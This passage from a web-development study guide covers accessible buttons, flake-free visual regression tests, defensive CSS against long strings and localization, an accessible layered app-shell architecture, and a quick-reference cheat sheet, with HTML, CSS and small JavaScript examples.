Summarize the chart's actual takeaway in `alt`, use a real `<button type="button">`, and pair automated CI `axe` checks with a 30-second manual **`Tab` → `Shift+Tab` → `Enter` → `Space` → `Escape`** smoke test!

```html
<article class="card">
    <img
        src="/q4-latency.png"
        width="400"
        height="200"
        alt="Q4 p99 latency dropped 42% from 120ms in October to 69ms in December" />
    <button class="cta-btn" type="button">Upgrade Plan</button>
</article>
<!-- Automated axe: 0 errors | Keyboard Tab + Space/Enter: works natively | VoiceOver: conveys full chart insight! -->
```

```css
.cta-btn {
    padding: 0.625rem 1rem;
    border: 1px solid transparent;
    border-radius: 8px;
    background: #2dd4bf;
    color: #042f2e;
    font-weight: 700;
}

.cta-btn:focus-visible {
    outline: 2px solid #f8fafc;
    outline-offset: 2px;
}
```

3. Flake-Free Visual Regression Test Harness Waiting on Fonts & Freezing Animations

```text
Scenario: Playwright `expect(page).toHaveScreenshot()` fails randomly on 1 out of 5 CI runs because web fonts swap 40ms late or a CSS spinner sits at a random rotation angle. Write the deterministic CSS/JS test-stabilization setup.
```

#### 1. Baseline: Immediate Screenshot After `page.goto()` **20% Flaky Pixel Diffs in CI**

Capturing before `document.fonts.ready` resolves compares fallback `Arial` on slow runners against `Inter` on fast runners.

```javascript
// Flaky snapshot: doesn't await document.fonts.ready or freeze infinite CSS spinners!
const flakyConfig = { animations: "allow", waitForFonts: false };
console.log(flakyConfig.waitForFonts); // false
```

#### 2. Optimal: Await `document.fonts.ready` + Disable Animations + Test `200%` Root Font Scale **0% CI Flake**

Wait for `document.fonts.ready`, pass `animations: "disabled"`, and run one extra assertion at `html { font-size: 200% }` to catch hardcoded-height clipping bugs automatically!

```css
/* Optional deterministic CI test class freezing live cursors & caret blink */
html[data-visual-test="true"] *,
html[data-visual-test="true"] *::before,
html[data-visual-test="true"] *::after {
    animation-duration: 0s !important;
    transition-duration: 0s !important;
    caret-color: transparent !important;
}
```

```javascript
// Deterministic pre-snapshot readiness checklist
function buildSnapshotPlan(viewports) {
    return viewports.flatMap((vp) => [
        { width: vp, theme: "dark", rootFontPct: 100, animations: "disabled", awaitFontsReady: true },
        { width: vp, theme: "light", rootFontPct: 100, animations: "disabled", awaitFontsReady: true },
        { width: vp, theme: "dark", rootFontPct: 200, animations: "disabled", awaitFontsReady: true },
    ]);
}

console.log(buildSnapshotPlan([375, 1280]).length); // 6 (covers mobile/desktop x dark/light/200%-zoom!)
```

---

<a id="44-defensive-css-and-anti-patterns"></a>

## 44. Defensive CSS & Production Anti-Patterns

### Theory

- **Fixed `height: 48px` on Text** `USE min-block-size: 48px!` <!-- bad -->
- **Flex Row Without `flex-wrap`/`gap`** `Buttons Collide on German i18n!` <!-- bad -->
- **Scroll Chaining Leak** `overscroll-behavior: contain` <!-- great -->
- **Scrollbar Gutter Shift** `scrollbar-gutter: stable` <!-- great -->

Mockups in Figma always contain tidy 3-word English titles, perfectly proportioned 16:9 photos, and exact 4-item navbars. **Production data is adversarial**: German translations expand button labels by `+40%`, a user pastes a 180-character unbroken SHA-256 URL, an avatar `404`s, or a modal's scrollbar vanishes and shifts the whole page `15px` sideways. **Defensive CSS** anticipates hostile real-world content before it breaks layout.

1. **The Top 8 Production CSS Anti-Patterns & Their Defensive Replacements:**
   1. **Fixed `height` on Text Containers (`height: 64px`) → Use `min-block-size: 64px`!** Fixed heights clip or spill text the moment copy wraps onto 2 lines, translates into German/Finnish, or zooms to `150%`.
   2. **Touching Sibling Controls Without `gap` (`justify-content: space-between` alone)** → Always pair `justify-content: space-between` with **`gap: 1rem`** (and `flex-wrap: wrap`) so two labels never kiss edge-to-edge when localized text grows!
   3. **Flex/Grid Text Blowout → Always set `min-inline-size: 0` on text flex children and `minmax(0, 1fr)` on primary Grid tracks**, paired with `overflow-wrap: break-word` on user-generated prose!
   4. **Distorted User Uploads → Pair `aspect-ratio` + `object-fit: cover` + a subtle `background-color` surface** (so slow-loading or broken images still hold a clean tinted frame instead of collapsing or stretching faces!).
   5. **Scroll Chaining From Modals/Sidebars Into Background Page → Add `overscroll-behavior: contain`** on scrolling drawers, chat panes, and dropdowns so hitting the bottom of a sidebar scroll doesn't start scrolling the underlying page!
   6. **`15px` Horizontal Layout Jump When Modals Lock Body Scroll or Short Pages Grow → Add `scrollbar-gutter: stable`** on scroll containers where content toggles between short (no scrollbar) and tall (vertical scrollbar)!
   7. **Accidental Image-Overlay Ghost Dragging / Blocking Clicks → Add `pointer-events: none; user-select: none;`** on purely decorative gradient scrims (`::after`) so users can still click buttons and select text underneath!
   8. **`!important` & Magic `z-index: 999999` Wars → Replace with `@layer` architecture, named `--z-dropdown: 20; --z-sticky: 40; --z-toast: 60;` scale tokens, `isolation: isolate`, and Top-Layer `<dialog>` / `[popover]`.**

```text
Example 1: What Happens to Un-Defensive vs Defensive Card Header Under German i18n + Long Token

English Mockup:   [ Billing ]                                      [ Edit ]
German + Token:   [ Abrechnungseinstellungen (org_9f8a7b6c5d...) ] [ Bearbeiten ]

A. Un-defensive (`display: flex; justify-content: space-between; height: 48px`):
   "Abrechnungseinstellungen..." slams straight into "Bearbeiten" with 0px gap, overflows 48px height, and blows past card right border!

B. Defensive (`display: flex; flex-wrap: wrap; justify-content: space-between; gap: 0.75rem 1rem; min-block-size: 48px`):
   Maintains >= 16px horizontal gap, wraps cleanly onto row 2 if needed, and expands height gracefully!
```

> **Analogy** 🛟
>
> **Picture it — bridge expansion joints**
>
> A rigid concrete span welded flush at `20°C` buckles and cracks on the first `38°C` summer afternoon or heavy freight convoy. **`min-block-size`**, **`gap`**, **`minmax(0, 1fr)`**, **`overflow-wrap: break-word`**, and **`overscroll-behavior: contain`** are steel expansion joints built into every component so extreme words, zoomed fonts, and missing assets flex cleanly without cracking neighboring panels.

> **Interactive animation:** `t44-defensive-css`

```javascript
// Automated Defensive-CSS static spec linter catching 3 classic production layout bombs
function auditDefensiveCss(cardSpec) {
    const issues = [];
    if (cardSpec.hasFixedHeightPx) issues.push("fixed-height-clips-zoomed-text");
    if (cardSpec.isFlexTextChild && !cardSpec.hasMinWidthZero) issues.push("flex-min-width-auto-blowout");
    if (!cardSpec.hasOverflowWrap) issues.push("long-token-horizontal-overflow");
    return issues;
}

console.log(
    JSON.stringify(
        auditDefensiveCss({
            hasFixedHeightPx: true,
            isFlexTextChild: true,
            hasMinWidthZero: false,
            hasOverflowWrap: false,
        })
    )
);
// ["fixed-height-clips-zoomed-text","flex-min-width-auto-blowout","long-token-horizontal-overflow"]
```

- **Strength — Survives localization (`+40%` string growth), `200%` accessibility zoom, and adversarial user-generated strings without emergency hotfixes.**
- **Weakness — `overflow-wrap: anywhere` changes `min-content` intrinsic sizing to `1` character!** Prefer **`overflow-wrap: break-word`** over `anywhere` inside tables and intrinsic flex items unless you explicitly want `min-content` to collapse down to single-letter width!

> **Tip**
>
> Subtle spec difference worth memorizing for interviews: **`overflow-wrap: break-word`** wraps long unbreakable tokens *without* lowering the element's `min-content` intrinsic width to 1 character, whereas **`overflow-wrap: anywhere`** sets `min-content` down to a single character (which can crush table columns or `auto` grid tracks to 1 letter wide!).

### Questions

1. Harden a Fragile Profile Header Against German Localization, 90-Char Webhook URLs, and 404 Avatars

```text
Scenario: Harden `.profile-header` against four real-world edge cases happening simultaneously:
  1. Display name is a 75-character unbroken string `" Maximilian_von_der_Vogelweide_Production_Service_Account_eu_central_1 "`.
  2. Action button translates from `"Edit"` to `"Kontoeinstellungen bearbeiten"`.
  3. Avatar URL returns HTTP 404 or a tall `600x1400` vertical phone portrait.
  4. User zooms browser font size to `175%`.
```

#### 1. Baseline: Mockup-Only CSS (`height: 72px`, No `gap`, No `min-width: 0`, Uncropped `<img>`) **4 Simultaneous Visual Failures**

Fixed `72px` clips zoomed text, missing `gap` slams name into button, portrait image stretches distortedly, and unbroken name blows out the card.

```html
<header class="profile-fragile">
    <img src="/portrait.jpg" width="48" height="48" alt="" />
    <div class="bio"><h2>Maximilian_von_der_Vogelweide_Service_Account</h2></div>
    <button type="button">Kontoeinstellungen bearbeiten</button>
</header>
```

```css
.profile-fragile {
    display: flex;
    justify-content: space-between;
    align-items: center;
    height: 72px; /* Clips on wrap or zoom! */
}
```

#### 2. Optimal: Defensive Flex Wrapping + `gap` + `min-block-size` + `min-inline-size: 0` + `object-fit: cover` **Bulletproof Under All 4 Stress Cases**

Every constraint gracefully degrades without clipping, overlapping, or distorting.

```html
<header class="profile-defensive">
    <img class="profile-avatar" src="/portrait.jpg" width="48" height="48" alt="Maximilian avatar" />
    <div class="profile-bio">
        <h2>Maximilian_von_der_Vogelweide_Service_Account</h2>
    </div>
    <button class="profile-cta" type="button">Kontoeinstellungen bearbeiten</button>
</header>
```

```css
.profile-defensive {
    display: flex;
    flex-wrap: wrap;
    align-items: center;
    justify-content: space-between;
    gap: 0.75rem 1rem; /* Guarantees >= 16px separation even when strings expand! */
    min-block-size: 72px; /* Expands safely at 200% zoom instead of clipping */
    padding: 0.75rem 1rem;
}

.profile-avatar {
    flex-shrink: 0;
    inline-size: 48px;
    block-size: 48px;
    aspect-ratio: 1;
    object-fit: cover; /* Crops 600x1400 portrait cleanly without squashing */
    border-radius: 50%;
    background: #1e293b; /* Clean fallback circle if image 404s or loads slowly */
}

.profile-bio {
    flex: 1 1 14rem;
    min-inline-size: 0;
    overflow-wrap: break-word; /* Breaks 75-char underscore token safely */
}

.profile-cta {
    flex-shrink: 0;
}
```

> **Interactive animation:** `q44-defensive-stress-test`

2. Stop Sidebar Scroll Chaining Into the Main Feed & Stop Tab-Switch `15px` Scrollbar Jitter

```text
Scenario: Fix two everyday desktop polish bugs:
  1. Scrolling to the bottom of a `.notifications-drawer` immediately starts scrolling the underlying article page behind it!
  2. Switching between a short `"Overview"` tab (no page scrollbar) and a tall `"Logs"` tab (15px vertical OS scrollbar) shifts the centered header navbar `7.5px` sideways!
```

#### 1. Baseline: Default `overscroll-behavior: auto` + Unreserved Scrollbar Gutter **Scroll Leak + 7.5px Navbar Jump**

Wheel momentum chains up to `window` at scroll boundaries, and appearing scrollbars steal `15px` from `100%` width.

```css
.notifications-drawer-bug {
    overflow-y: auto; /* Momentum chains to underlying body when drawer hits bottom! */
}
```

#### 2. Optimal: `overscroll-behavior: contain` + `scrollbar-gutter: stable` **Zero Scroll Leak + Rock-Steady Centered Shell**

`overscroll-behavior: contain` traps wheel/touch scroll momentum inside the drawer, and `scrollbar-gutter: stable` reserves consistent scrollbar space on `html` whether content is short or tall!

```html
<aside class="notifications-drawer" aria-label="Notifications">
    <p>Notification items...</p>
</aside>
```

```css
html {
    scrollbar-gutter: stable; /* Prevents 7.5px horizontal navbar jump between short & tall tabs! */
}

.notifications-drawer {
    max-block-size: 24rem;
    overflow-y: auto;
    overscroll-behavior: contain; /* Stops scroll momentum from chaining to background document! */
}
```

3. Fix Unclickable Card Buttons Blocked by a Decorative Gradient Scrim Overlay (`pointer-events: none`)

```text
Scenario: A hero card adds `.hero-card::after` (`position: absolute; inset: 0; background: radial-gradient(...)`) for atmospheric lighting. Suddenly users report they cannot click the `"Get Started"` button or highlight text inside `.hero-card`! Fix the hit-testing layer.
```

#### 1. Baseline: Full-Inset `::after` Overlay Intercepting Mouse Hit-Testing **Blocks All Clicks & Text Selection**

In DOM paint order, `::after` renders *after* normal children, intercepting every mouse click across `inset: 0`!

```html
<section class="hero-blocked">
    <h2>Edge Compute</h2>
    <button type="button">Get Started</button>
</section>
```

```css
.hero-blocked {
    position: relative;
}
.hero-blocked::after {
    content: "";
    position: absolute;
    inset: 0;
    background: radial-gradient(circle at 100% 0%, rgb(45 212 191 / 0.14), transparent 60%);
}
```

#### 2. Optimal: `pointer-events: none` on Purely Decorative Overlays **Clicks & Selection Pass Straight Through**

`pointer-events: none` excludes the decorative lighting scrim from mouse/touch hit-testing completely while keeping its pixels visible.

```html
<section class="hero-clickable">
    <h2>Edge Compute</h2>
    <button type="button">Get Started</button>
</section>
```

```css
.hero-clickable {
    position: relative;
}

.hero-clickable::after {
    content: "";
    position: absolute;
    inset: 0;
    background: radial-gradient(circle at 100% 0%, rgb(45 212 191 / 0.14), transparent 60%);
    pointer-events: none; /* Hit-testing passes straight through to button & text! */
}
```

---

<a id="45-end-to-end-responsive-app-shell"></a>

## 45. End-to-End Architecture Walkthrough: Accessible, Themeable App Shell

### Theory

- **Cascade Contract** `@layer reset, tokens, base, components, utilities` <!-- great -->
- **Page Shell Engine** `CSS Grid + 100dvh + sticky` <!-- great -->
- **Card Interior Alignment** `subgrid + @container` <!-- great -->
- **Zero-JS Overlays** `<dialog> + [popover] + anchor-name` <!-- great -->

How do all forty-four topics fit together inside **one real production system**? When building a modern multi-panel cloud console or SaaS dashboard, each layer of the platform owns one cleanly separated job:

1. **HTML Landmark & Accessibility Spine:**
   - First element in `<body>`: `.sr-only-focusable` **"Skip to main content"** link targeting `<main id="main" tabindex="-1">`, plus `scroll-padding-top` on `:root` so focused controls never hide under sticky bars.
   - Distinct semantic landmarks: `<header>` (`banner`), `<nav aria-label="Primary">`, `<main id="main">`, `<aside aria-label="Inspector">`, and persistent `<div role="status" aria-live="polite">` for async notifications.
   - Zero-JS native overlays: `<button popovertarget="quick-actions">` anchored via `anchor-name` + `position-try-fallbacks: flip-block`, and `<dialog>` modals animated cleanly with `@starting-style` + `allow-discrete`.
2. **Layered Token & Stylesheet Architecture:**
   - Entry file opens with **`@layer reset, tokens, base, vendor, components, utilities;`**.
   - `@layer tokens` declares `color-scheme: light dark`, `oklch()` / `light-dark()` semantic tokens, and fluid `clamp()` spacing & typography scales.
   - `@layer reset` sets `box-sizing: border-box`, `img, svg { display: block; max-inline-size: 100%; }`, and `button, input, select, textarea { font: inherit; color: inherit; }`.
3. **Two-Tier Layout Strategy (Page Shell `@media` + Component `@container` + `subgrid`):**
   - **Outer Page Shell (`@media (width >= 56rem)`):** Mobile single-column stack upgrading to `grid-template-columns: 240px minmax(0, 1fr)` (`minmax(0, 1fr)` prevents `<pre>` and wide tables from blowing out `<main>`!).
   - **Inner Metric Cards (`repeat(auto-fit, minmax(min(100%, 16rem), 1fr))` + `subgrid` + `@container`):** Every card slot declares `container: card / inline-size` while inner cards align headers, bodies, and footers across rows via `subgrid`, rendering `border: 1px solid transparent` and `outline: 2px solid transparent` on focus so Windows High Contrast Mode works out of the box!

```text
Example 1: Complete Production App-Shell Responsibility Stack

  [1. HTML Spine]     Skip-link -> <header> + <nav> + <main id="main"> + <dialog> + [popover] + role="status"
         │
  [2. @layer Stack]   reset -> tokens (oklch + light-dark) -> base -> vendor -> components -> utilities
         │
  [3. Outer Shell]    CSS Grid (`240px minmax(0, 1fr)` @ >= 56rem) + `min-block-size: 100dvh` + `overflow-x: clip`
         │
  [4. Inner Cards]    `auto-fit` `minmax(min(100%, 16rem), 1fr)` + `container-type: inline-size` + `subgrid`
         │
  [5. Motion & Perf]  `transform`/`opacity` + `prefers-reduced-motion` + below-fold `content-visibility: auto`
```

> **Analogy** 🏛️
>
> **Picture it — seismic-rated modern building**
>
> **HTML Landmarks** are the structural steel columns, fire exits, and Braille floor signs. **`@layer` & semantic `oklch` tokens** are the central electrical and lighting buses. **CSS Grid** pours the floorplan wings, **`@container` queries** let modular office pods snap into narrow or wide bays automatically, and **Top-Layer `<dialog>`/`[popover]`** floats emergency HUD signage cleanly above every partition wall.

> **Interactive animation:** `t45-app-shell-blueprint`

```javascript
// Production App-Shell architectural readiness checklist verifier
function verifyAppShellContract(shell) {
    const checks = {
        landmarksValid: shell.hasSkipLink && shell.visibleMainCount === 1,
        cascadeLayered: shell.layers[0] === "reset" && shell.layers[shell.layers.length - 1] === "utilities",
        gridBlowoutSafe: shell.mainTrack === "minmax(0, 1fr)",
        containerResponsive: shell.usesContainerQueries,
        forcedColorsSafe: shell.usesTransparentOutlineAndBorders,
    };
    return { allPassed: Object.values(checks).every(Boolean), checks };
}

console.log(
    JSON.stringify(
        verifyAppShellContract({
            hasSkipLink: true,
            visibleMainCount: 1,
            layers: ["reset", "tokens", "base", "components", "utilities"],
            mainTrack: "minmax(0, 1fr)",
            usesContainerQueries: true,
            usesTransparentOutlineAndBorders: true,
        })
    )
);
// {"allPassed":true,"checks":{"landmarksValid":true,"cascadeLayered":true,"gridBlowoutSafe":true,"containerResponsive":true,"forcedColorsSafe":true}}
```

- **Strength — Zero fragile coupling between page layout and reusable cards.** Redesigning the sidebar width from `240px` to `320px` automatically triggers `@container` breakpoints on cards inside `<main>` without touching a single media query!
- **Weakness — Putting `container-type: inline-size` AND `grid-row: span 3; grid-template-rows: subgrid` on the *exact same element* disables `subgrid`!** Because `inline-size` containment creates an independent formatting context (`contain: layout`), a query container cannot simultaneously share `subgrid` tracks with its parent! Solution: use `subgrid` when cross-card row track alignment is primary, OR put `@container` on an inner body wrapper inside the subgridded card!

> **Warning**
>
> Memorize that subtle interaction rule: **`container-type: inline-size` implies `contain: layout`, which prevents that same element from acting as a `subgrid` of its parent!** If a card uses `grid-template-rows: subgrid` across `[header, body, footer]`, place `container-type: inline-size` on `.card-body` (inside row 2) rather than on `.card` itself!

### Questions

1. Assemble the Complete Layered App Shell (`@layer`, Skip-Link, Sticky Sidebar, Blowout-Safe `<main>`, and Print Reset)

```text
Scenario: Write the production HTML + layered CSS foundation for a multi-theme observability console supporting Light/Dark `light-dark()` tokens, mobile-to-desktop Grid transition (`56rem`), sticky sidebar navigation, skip-link accessibility, and multi-page `@media print` export.
```

#### 1. Baseline: Unlayered `100vh` `240px 1fr` Div-Soup Shell **Clipped Mobile Bar + `<pre>` Blowout + 1-Page Print Bug**

Uses `<div>`s instead of landmarks, `100vh` clips mobile bottom bars, `1fr` blows out on wide `<pre>` logs, and `overflow: hidden` truncates printouts.

```html
<div class="shell-naive">
    <div class="side">Menu</div>
    <div class="content"><pre>Long log line...</pre></div>
</div>
```

```css
.shell-naive {
    display: grid;
    grid-template-columns: 240px 1fr;
    height: 100vh;
    overflow: hidden;
}
```

#### 2. Optimal: Semantic Landmarks + `@layer` + `100dvh` + `240px minmax(0, 1fr)` + Print Unclip **Production-Grade Shell**

Combines every core architectural invariant cleanly in ~55 lines of zero-dependency HTML and CSS.

```html
<a class="sr-only sr-only-focusable" href="#main-view">Skip to main content</a>

<div class="app-shell">
    <header class="app-sidebar">
        <nav aria-label="Primary">
            <a href="/overview" aria-current="page">Overview</a>
            <a href="/traces">Traces</a>
        </nav>
    </header>

    <main id="main-view" class="app-main" tabindex="-1">
        <h1>Cluster Overview</h1>
        <div class="card-matrix">
            <article class="telemetry-card">P99 Latency: 28 ms</article>
            <article class="telemetry-card">Error Budget: 99.98%</article>
        </div>
    </main>
</div>

<div id="live-announcer" class="sr-only" role="status" aria-live="polite"></div>
```

```css
@layer reset, tokens, base, components, utilities;

@layer reset {
    *, *::before, *::after { box-sizing: border-box; }
    body { margin: 0; }
    img, svg { display: block; max-inline-size: 100%; }
    button, input, select, textarea { font: inherit; color: inherit; }
}

@layer tokens {
    :root {
        color-scheme: light dark;
        --bg-page: light-dark(#f8fafc, #0b0d10);
        --bg-card: light-dark(#ffffff, #11151a);
        --fg-base: light-dark(#0f172a, #e2e8f0);
        --border-line: light-dark(#e2e8f0, #28303a);
        --accent: light-dark(#0f766e, #2dd4bf);
    }
}

@layer base {
    body {
        background: var(--bg-page);
        color: var(--fg-base);
        font-family: system-ui, -apple-system, sans-serif;
        line-height: 1.6;
    }
}

@layer components {
    .app-shell {
        display: grid;
        min-block-size: 100vh;
        min-block-size: 100dvh;
    }

    @media (width >= 56rem) {
        .app-shell {
            grid-template-columns: 240px minmax(0, 1fr);
        }
        .app-sidebar {
            position: sticky;
            inset-block-start: 0;
            align-self: start;
            block-size: 100dvh;
            overflow-y: auto;
            overscroll-behavior: contain;
            border-inline-end: 1px solid var(--border-line);
        }
    }

    .card-matrix {
        display: grid;
        grid-template-columns: repeat(auto-fit, minmax(min(100%, 16rem), 1fr));
        gap: 1rem;
    }

    .telemetry-card {
        padding: 1.25rem;
        border-radius: 12px;
        background: var(--bg-card);
        border: 1px solid var(--border-line);
        font-variant-numeric: tabular-nums;
    }
}

@media print {
    .app-sidebar { display: none !important; }
    .app-shell { display: block !important; min-block-size: auto !important; }
}
```

> **Interactive animation:** `q45-app-shell-integration`

2. Resolve the `subgrid` + `container-type: inline-size` Containment Conflict on Dashboard Cards

```text
Scenario: You want `.metric-card` to align its `[header, body, footer]` rows across sibling cards via `grid-template-rows: subgrid`, AND you want charts inside `.metric-card`'s body to adapt via `@container (inline-size >= 20rem)`.
Bug: Putting `container-type: inline-size` directly on `.metric-card` disables `subgrid` row alignment! Architect the 2-element hierarchy so BOTH `subgrid` AND `@container` work simultaneously!
```

#### 1. Baseline: `subgrid` + `container-type: inline-size` on Same `.metric-card` **`subgrid` Disabled by Layout Containment!**

`container-type: inline-size` implies `contain: layout`, forcing `.metric-card` into an independent formatting context that **cannot** share parent subgrid tracks!

```html
<article class="metric-card-conflict">
    <header><h3>Throughput</h3></header>
    <div class="card-body"><div class="chart">...</div></div>
    <footer>Updated 2s ago</footer>
</article>
```

```css
.metric-card-conflict {
    display: grid;
    grid-row: span 3;
    grid-template-rows: subgrid;
    container-type: inline-size; /* CONFLICT: contain: layout cancels subgrid! */
}
```

#### 2. Optimal: Outer `.metric-card` Owns `subgrid`; Inner `.card-body` Owns `container-type: inline-size` **Both Work Together!**

Keep `.metric-card` free of containment so `[header, .card-body, footer]` lock onto parent `subgrid` rows, and declare `container: body / inline-size` on `.card-body` so `.chart` inside queries `.card-body`'s exact width!

```html
<article class="metric-card">
    <header><h3>Throughput</h3></header>
    <div class="card-body">
        <div class="chart-layout">Chart + Legend</div>
    </div>
    <footer>Updated 2s ago</footer>
</article>
<!-- Verified: headers & footers align across sibling cards via subgrid, AND .chart-layout responds to @container! -->
```

```css
.metric-card {
    display: grid;
    grid-row: span 3;
    grid-template-rows: subgrid;
}

.card-body {
    container: card-body / inline-size; /* Safe inside row 2 of subgrid! */
}

@container card-body (inline-size >= 20rem) {
    .chart-layout {
        display: grid;
        grid-template-columns: 1fr 120px;
    }
}
```

3. Combine Zero-JS Top-Layer Action Menu (`popover` + Anchor) & Animated `<dialog>` Inside the App Shell

```text
Scenario: Each `.metric-card` header has a `"Configure"` menu opening a collision-aware Top-Layer `[popover]` (with `anchor-scope` so 12 cards don't collide!), including an item that triggers a native `<dialog>` modal with smooth `@starting-style` fade.
```

#### 1. Baseline: `position: absolute` Menu Clipped by Card Containment **Clipped Inside `.card-body` Containment!**

Because `@container` / `contain: paint` clips overflowing children, non-Top-Layer absolute menus get sliced off at the card edge.

```css
.menu-trapped {
    position: absolute; /* Clipped by any ancestor overflow: clip or contain: paint! */
}
```

#### 2. Optimal: `anchor-scope` Per Card + Top-Layer `popover="auto"` + `position-try-fallbacks: flip-block` **Zero Clipping & Zero Collision**

`anchor-scope: --card-menu` scopes the anchor name locally per card instance while Top-Layer `[popover]` escapes all ancestor containment!

```html
<article class="metric-card-scoped">
    <header class="card-head">
        <h3>Throughput</h3>
        <button class="menu-btn" type="button" popovertarget="cfg-1" aria-label="Configure Throughput">&bull;&bull;&bull;</button>
        <div id="cfg-1" class="cfg-popover" popover="auto">
            <button type="button">Edit Threshold</button>
            <button type="button">Export CSV</button>
        </div>
    </header>
</article>
```

```css
.metric-card-scoped {
    anchor-scope: --card-menu;
}

.menu-btn {
    anchor-name: --card-menu;
}

.cfg-popover:popover-open {
    display: grid;
    gap: 4px;
    margin: 0;
    margin-block: 6px;
    padding: 6px;
    border: 1px solid var(--border-line, #28303a);
    border-radius: 8px;
    background: var(--bg-card, #171c22);
}

@supports (anchor-name: --a) {
    .cfg-popover {
        position: fixed;
        position-anchor: --card-menu;
        position-area: block-end span-inline-start;
        position-try-fallbacks: flip-block, flip-inline;
    }
}
```

---

<a id="46-cheat-sheet"></a>

## 46. Cheat Sheet

### Theory

- **Coverage** `HTML5 · Cascade · Layout · a11y · Perf` <!-- great -->
- **Format** `Numbered Fast-Lookup Rules` <!-- great -->

Keep these high-frequency formulas, precedence ladders, and defensive resets at your fingertips during code reviews and interviews.

#### 1. HTML Semantics, Media & Forms Quick Reference

1. **Standards Mode & Mobile Viewport:** Start every document with `<!DOCTYPE html>`, `<html lang="en">`, `<meta charset="UTF-8">` (in first 1024 bytes), and `<meta name="viewport" content="width=device-width, initial-scale=1">` (never `user-scalable=no`).
2. **Script Loading:** `<script defer>` (or `<script type="module">`) downloads in parallel and executes in order after DOM parse; `<script async>` executes out-of-order the instant bytes arrive; plain `<script>` blocks HTML parsing.
3. **Font Preload Rule:** `<link rel="preload" href="/f.woff2" as="font" type="font/woff2" crossorigin>` **always requires `crossorigin`**, even same-origin, or the font downloads twice!
4. **Landmarks & Interactive Contract:** At most **one visible `<main>`**; label multiple `<nav>` blocks via `aria-label`; never skip heading ranks (`h1 → h2 → h3`); `<a href="...">` changes URLs, `<button type="button">` mutates UI state; **never nest interactive elements** (`<button>` inside `<a>`).
5. **Images & Core Web Vitals:** Always include intrinsic `width` + `height` (`0.00` CLS); above-the-fold LCP hero uses `fetchpriority="high"` (never `loading="lazy"`!); off-screen media uses `loading="lazy" decoding="async"`.
6. **Forms & Serialization:** `id` binds `<label for="id">`; `name` serializes into `FormData` (no `name` or `disabled` = omitted; `readonly` = submitted!); use `type="text" inputmode="numeric" autocomplete="one-time-code"` for OTPs/ZIPs so leading zeros survive; keep input `font-size >= 1rem` (`16px`) to prevent iOS Safari auto-zoom; use `:user-invalid` instead of premature `:invalid`.

#### 2. Cascade, Specificity, Layers & Scoping Precedence

1. **Author Normal Precedence (Lowest → Highest):** Earlier `@layer` (`reset`) → Later `@layer` (`utilities`) → **Unlayered CSS** → Inline `style="..."` → `@keyframes` → Transitions.
2. **`!important` Inversion Rule:** Inside `!important`, **earlier layers beat later layers and unlayered CSS** (`@layer reset !important` > `@layer utilities !important` > unlayered `!important`)!
3. **Specificity Tuple `(A, B, C)`:** `A` = `#id`; `B` = `.class`, `[attr]`, `:pseudo-class`; `C` = `tag`, `::pseudo-element`. Compares lexicographically (`(1, 0, 0)` beats `(0, 99, 99)`). `:where(...)` = `(0, 0, 0)`; `:is()`, `:not()`, `:has()` take their **most specific argument**.
4. **Donut Scoping:** `@scope (.card) to (.slot)` styles inside `.card` and stops cleanly at `.slot`, breaking equal-specificity ties by **nearest DOM ancestor proximity**.

#### 3. Box Model, Sizing, Layout & Stacking Formulas

1. **Universal Box & Media Reset:** `*, *::before, *::after { box-sizing: border-box; }` + `img, svg, video, canvas { display: block; max-inline-size: 100%; }` (eliminates the `4px` inline baseline descender gap!).
2. **Margin Collapse Containment:** Vertical margins collapse (`max(M1, M2)`) only in normal block flow; contain parent/child margin leaks cleanly with **`display: flow-root`** (zero clipping!).
3. **Fluid Zoom-Safe Sizing:** `clamp(1.5rem, 2.5vw + 1rem, 3rem)` (always mix `rem` with `vw` so `200%` browser zoom works!); use `100dvh` (`100vh` fallback) for mobile full-height shells; use `overflow-x: clip` instead of `overflow: hidden` so `position: sticky` (with `align-self: start`) keeps working!
4. **Flexbox Math & Blowout Fix:** `flex: 1` = `1 1 0%` (equal widths); negative overflow shrinks weighted by `flex-shrink × flex-basis`; always add **`min-inline-size: 0`** on flex text wrappers so `text-overflow: ellipsis` works, and `flex-shrink: 0` on icons!
5. **CSS Grid Recipes:** Primary content column = **`minmax(0, 1fr)`** (plain `1fr` = `minmax(auto, 1fr)` and blows out on `<pre>`!); zero-media-query grid = **`repeat(auto-fit, minmax(min(100%, 16rem), 1fr))`** (`auto-fit` collapses empty tracks; `auto-fill` keeps empty slots); cross-card row alignment = `grid-row: span 3; grid-template-rows: subgrid`.
6. **Container Queries & Top Layer:** Put `container: card / inline-size` on the **outer slot** (containers cannot query themselves, and cannot be `subgrid` on the same node!); promote `<dialog>` (`showModal()`) and `[popover]` to the **Top Layer**, tethered via `anchor-name` + `position-anchor` + `position-try-fallbacks: flip-block` (with `margin: 0` reset and `anchor-scope` inside lists); seal local `z-index: -1` flourishes with **`isolation: isolate`**.

#### 4. Accessibility, Color, Typography, Performance & High-Contrast Rules

1. **Accessible Name Priority:** `aria-labelledby` > `aria-label` > native `<label for>` / `alt` > inner text > `title`. Always start `aria-label` with visible button text (WCAG 2.5.3 Label in Name). Hide closed off-canvas drawers with **`inert`** (never `aria-hidden="true"` alone on focusable descendants!).
2. **WCAG Contrast & Perceptual Color:** Normal text `>= 4.5 : 1`, large text & UI borders `>= 3.0 : 1`; build multi-hue tokens in **`oklch(L C H)`** + `color-mix(in oklch, ...)` + `light-dark(light, dark)` under `:root { color-scheme: light dark; }`.
3. **Typography:** Always declare **unitless `line-height`** (`1.5–1.7` body, `1.15` headings), `max-inline-size: 65ch` prose measure, `text-wrap: balance` on headings, `font-weight: 100 900` range in variable `@font-face`, and `font-variant-numeric: tabular-nums` on live numbers.
4. **120fps Performance & Forced-Colors:** Animate **`transform` and `opacity`** (use `@starting-style` + `display/overlay allow-discrete` for `<dialog>`/`[popover]` fades, and **FLIP** / **View Transitions** for layout reorders); skip off-screen rendering via **`content-visibility: auto; contain-intrinsic-size: auto 400px`**; use **`outline: 2px solid transparent`** and **`border: 1px solid transparent`** so Windows High Contrast (`forced-colors: active`) stays 100% visible!

---

<a id="47-pattern-recognition-playbook"></a>

## 47. Pattern-Recognition & Decision Playbook

### Theory

- **Decision Rules** `22 Production Symptom -> Fix Mappings` <!-- great -->
- **Goal** `Zero Trial-and-Error Guessing` <!-- great -->

When you hit a layout, accessibility, cascade, or rendering problem in production or an interview, match the symptom directly to its exact platform primitive:

